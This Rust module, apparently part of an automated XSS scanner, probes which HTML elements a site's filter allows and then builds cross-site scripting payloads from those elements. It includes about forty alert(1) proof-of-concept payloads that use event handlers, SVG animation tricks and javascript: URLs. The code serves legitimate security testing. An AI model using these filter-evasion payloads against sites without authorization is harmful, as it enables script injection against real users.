//! Which elements a filter lets through, for one that leaves nothing of a value
//! with any other element in it.
//!
//! The catalog holds few payloads for a rare element, and a filter with a list
//! of allowed ones refuses the rest one by one. So once the first payloads are
//! gone without a trace, the elements are asked for by name, and the payloads are
//! made of those that came back.

use super::*;
use crate::parameter_analysis::InjectionContext;
use crate::scanning::markers::{close_marker, open_marker};

/// Payloads without a trace before the elements are asked for. By then most
/// parameters that can be exploited are.
pub(super) const PAYLOADS_BEFORE_ASKING: usize = 15;

/// An unknown element stands for all of them.
const ANY: &str = "xss";

/// The elements with a use below. SVG names are only of use with `svg`.
const TAGS: &[&str] = &[
    ANY,
    "svg",
    "animate",
    "set",
    "animatetransform",
    "animatemotion",
    "image",
    "text",
    "a",
    "b",
    "p",
    "div",
    "img",
    "body",
    "script",
    "style",
    "iframe",
    "object",
    "video",
    "audio",
    "input",
    "button",
    "form",
    "select",
    "textarea",
    "details",
];

/// Handlers that need no more than the element, which `{T}` stands for. The
/// first two fire on their own. By its class one is found again that comes back
/// written another way.
const ON_ANY: &[&str] = &[
    "<{T} oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto class={CLASS}>",
    "<{T} onfocus=alert(1) autofocus tabindex=1 class={CLASS}>",
    "<{T} onmouseover=alert(1) class={CLASS}>x",
    "<{T} onpointerenter=alert(1) class={CLASS}>x",
    "<{T} onpointermove=alert(1) class={CLASS}>x",
    "<{T} onpointerrawupdate=alert(1) class={CLASS}>x",
    "<{T} onclick=alert(1) class={CLASS}>x",
    "<{T} onpointerdown=alert(1) class={CLASS}>x",
    "<{T} ontouchstart=alert(1) class={CLASS}>x",
    "<{T} ondblclick=alert(1) class={CLASS}>x",
    "<{T} onauxclick=alert(1) class={CLASS}>x",
    "<{T} onwheel=alert(1) class={CLASS}>x",
    "<{T} onscrollend=alert(1) style=display:block;overflow:auto;height:9px class={CLASS}>x<br><br>x",
    "<{T} onkeydown=alert(1) contenteditable class={CLASS}>x",
    "<{T} onbeforeinput=alert(1) contenteditable class={CLASS}>x",
    "<{T} oncopy=alert(1) class={CLASS}>x",
    "<{T} onpaste=alert(1) contenteditable class={CLASS}>x",
];

/// Payloads, and the elements each one needs. Chrome runs all of them. A URL is
/// verified by the marker of its element.
const WITH_TAGS: &[(&[&str], &str)] = &[
    (&["script"], "<script>alert(1)</script>"),
    (&["svg"], "<svg onload=alert(1)>"),
    (&["img"], "<img src=x onerror=alert(1)>"),
    (&["body"], "<body onpageshow=alert(1)>"),
    (&["body"], "<body onload=alert(1)>"),
    (
        &["svg", "animate"],
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    ),
    (
        &["svg", "set"],
        "<svg><set onbegin=alert(1) attributeName=x>",
    ),
    (
        &["svg", "animatetransform"],
        "<svg><animatetransform onbegin=alert(1) attributeName=transform>",
    ),
    (
        &["svg", "animatemotion"],
        "<svg><animatemotion onbegin=alert(1)>",
    ),
    (&["svg", "image"], "<svg><image href=x onerror=alert(1)>"),
    (&["video"], "<video src=x onerror=alert(1)>"),
    (&["audio"], "<audio src=x onerror=alert(1)>"),
    (&["style"], "<style onload=alert(1)></style>"),
    (&["object"], "<object data=x onerror=alert(1)>"),
    (&["input"], "<input type=image src=x onerror=alert(1)>"),
    (&["iframe"], "<iframe onload=alert(1)>"),
    (
        &["iframe"],
        "<iframe src=javascript:alert(1) class={CLASS}>",
    ),
    (&["details"], "<details open ontoggle=alert(1)>"),
    (&["a"], "<a href=javascript:alert(1) class={CLASS}>x</a>"),
    (
        &["form", "button"],
        "<form><button formaction=javascript:alert(1) class={CLASS}>x",
    ),
    (
        &["form", "input"],
        "<form action=javascript:alert(1) class={CLASS}><input type=submit>",
    ),
    (
        &["svg", "a", "animate", "text"],
        "<svg><a><animate attributeName=href values=javascript:alert(1) class={CLASS} /><text x=20 y=20>x</text></a>",
    ),
    (
        &["svg", "a", "set", "text"],
        "<svg><a><set attributeName=href to=javascript:alert(1) class={CLASS} /><text x=20 y=20>x</text></a>",
    ),
    (&["body"], "<body onresize=alert(1)>"),
    (&["body"], "<body onhashchange=alert(1)>"),
];

/// `tag` as it is asked for: a start tag that its surroundings can be told by.
pub(super) fn question(tag: &str) -> String {
    format!("{}<{tag}>{}", open_marker(), close_marker())
}

/// The payloads that need none but the elements in `allowed`.
fn payloads_from(allowed: &[&str]) -> Vec<String> {
    let has = |tag: &&str| allowed.contains(tag);
    let mut out: Vec<String> = WITH_TAGS
        .iter()
        .filter(|(needs, _)| needs.iter().all(&has))
        .map(|(_, payload)| crate::scanning::markers::fill_markers(payload))
        .collect();
    // Which one hardly matters: a filter looks at handler names on their own.
    let tag = [ANY, "b", "p", "div", "a", "button", "img", "svg", "input"]
        .into_iter()
        .chain(["select", "textarea", "details", "video", "form", "body"])
        .find(has);
    if let Some(tag) = tag {
        let on_tag =
            |payload: &&str| crate::scanning::markers::fill_markers(&payload.replace("{T}", tag));
        out.extend(ON_ANY.iter().map(on_tag));
    }
    out
}

impl ScanWorkerCtx {
    /// Whether `param` may have a filter to ask.
    pub(super) fn may_filter_tags(&self, param: &Param) -> bool {
        let blocked = |c: char| {
            let invalid = param.invalid_specials.as_ref();
            invalid.is_some_and(|i| i.contains(&c))
        };
        !self.args.sxss
            && !self.args.only_custom_payload
            && matches!(
                param.injection_context,
                None | Some(InjectionContext::Html(None))
            )
            && param.inert_closer.is_none()
            && !blocked('<')
            && !blocked('>')
    }

    /// The page that `value` gets, empty if there is none.
    async fn page_for(
        &self,
        param: &Param,
        value: String,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> String {
        let (_, body, ..) = self
            .fetch_reflection(param, &value, waf_streak, false)
            .await;
        body.map_or_else(String::new, |body| body.text)
    }

    /// Payloads made of the elements that `param`'s filter lets through, and whether
    /// these are all: then it is after something else. Costs one request, and one for
    /// each element if the filter refuses the value for the others in it.
    pub(super) async fn payloads_for_allowed_tags(
        &self,
        param: &Param,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> (Vec<Payload>, bool) {
        let all: String = TAGS.iter().map(|tag| question(tag)).collect();
        let page = self.page_for(param, all, waf_streak).await;
        let mut allowed: Vec<&str> = TAGS.to_vec();
        allowed.retain(|tag| page.contains(&question(tag)));
        // Nothing left between two markers: the elements were removed, not refused.
        let removed = page.contains(&format!("{}{}", open_marker(), close_marker()));
        if allowed.is_empty() && !removed {
            for tags in TAGS.chunks(self.request_concurrency()) {
                if self.cancelled() {
                    break;
                }
                let pages = tags
                    .iter()
                    .map(|tag| self.page_for(param, question(tag), waf_streak));
                let pages = futures::future::join_all(pages).await;
                let answers = tags.iter().zip(&pages);
                let back = answers.filter(|(tag, page)| page.contains(&question(tag)));
                allowed.extend(back.map(|(tag, _)| *tag));
            }
        }
        crate::dbg_log!("param {}: allowed elements {:?}", param.name, allowed);
        let payloads = payloads_from(&allowed);
        let payloads =
            crate::scanning::xss_common::apply_custom_alert_substitution(payloads, &self.args);
        let payloads = payloads.into_iter().map(Payload::new).collect();
        (payloads, allowed.len() == TAGS.len())
    }
}
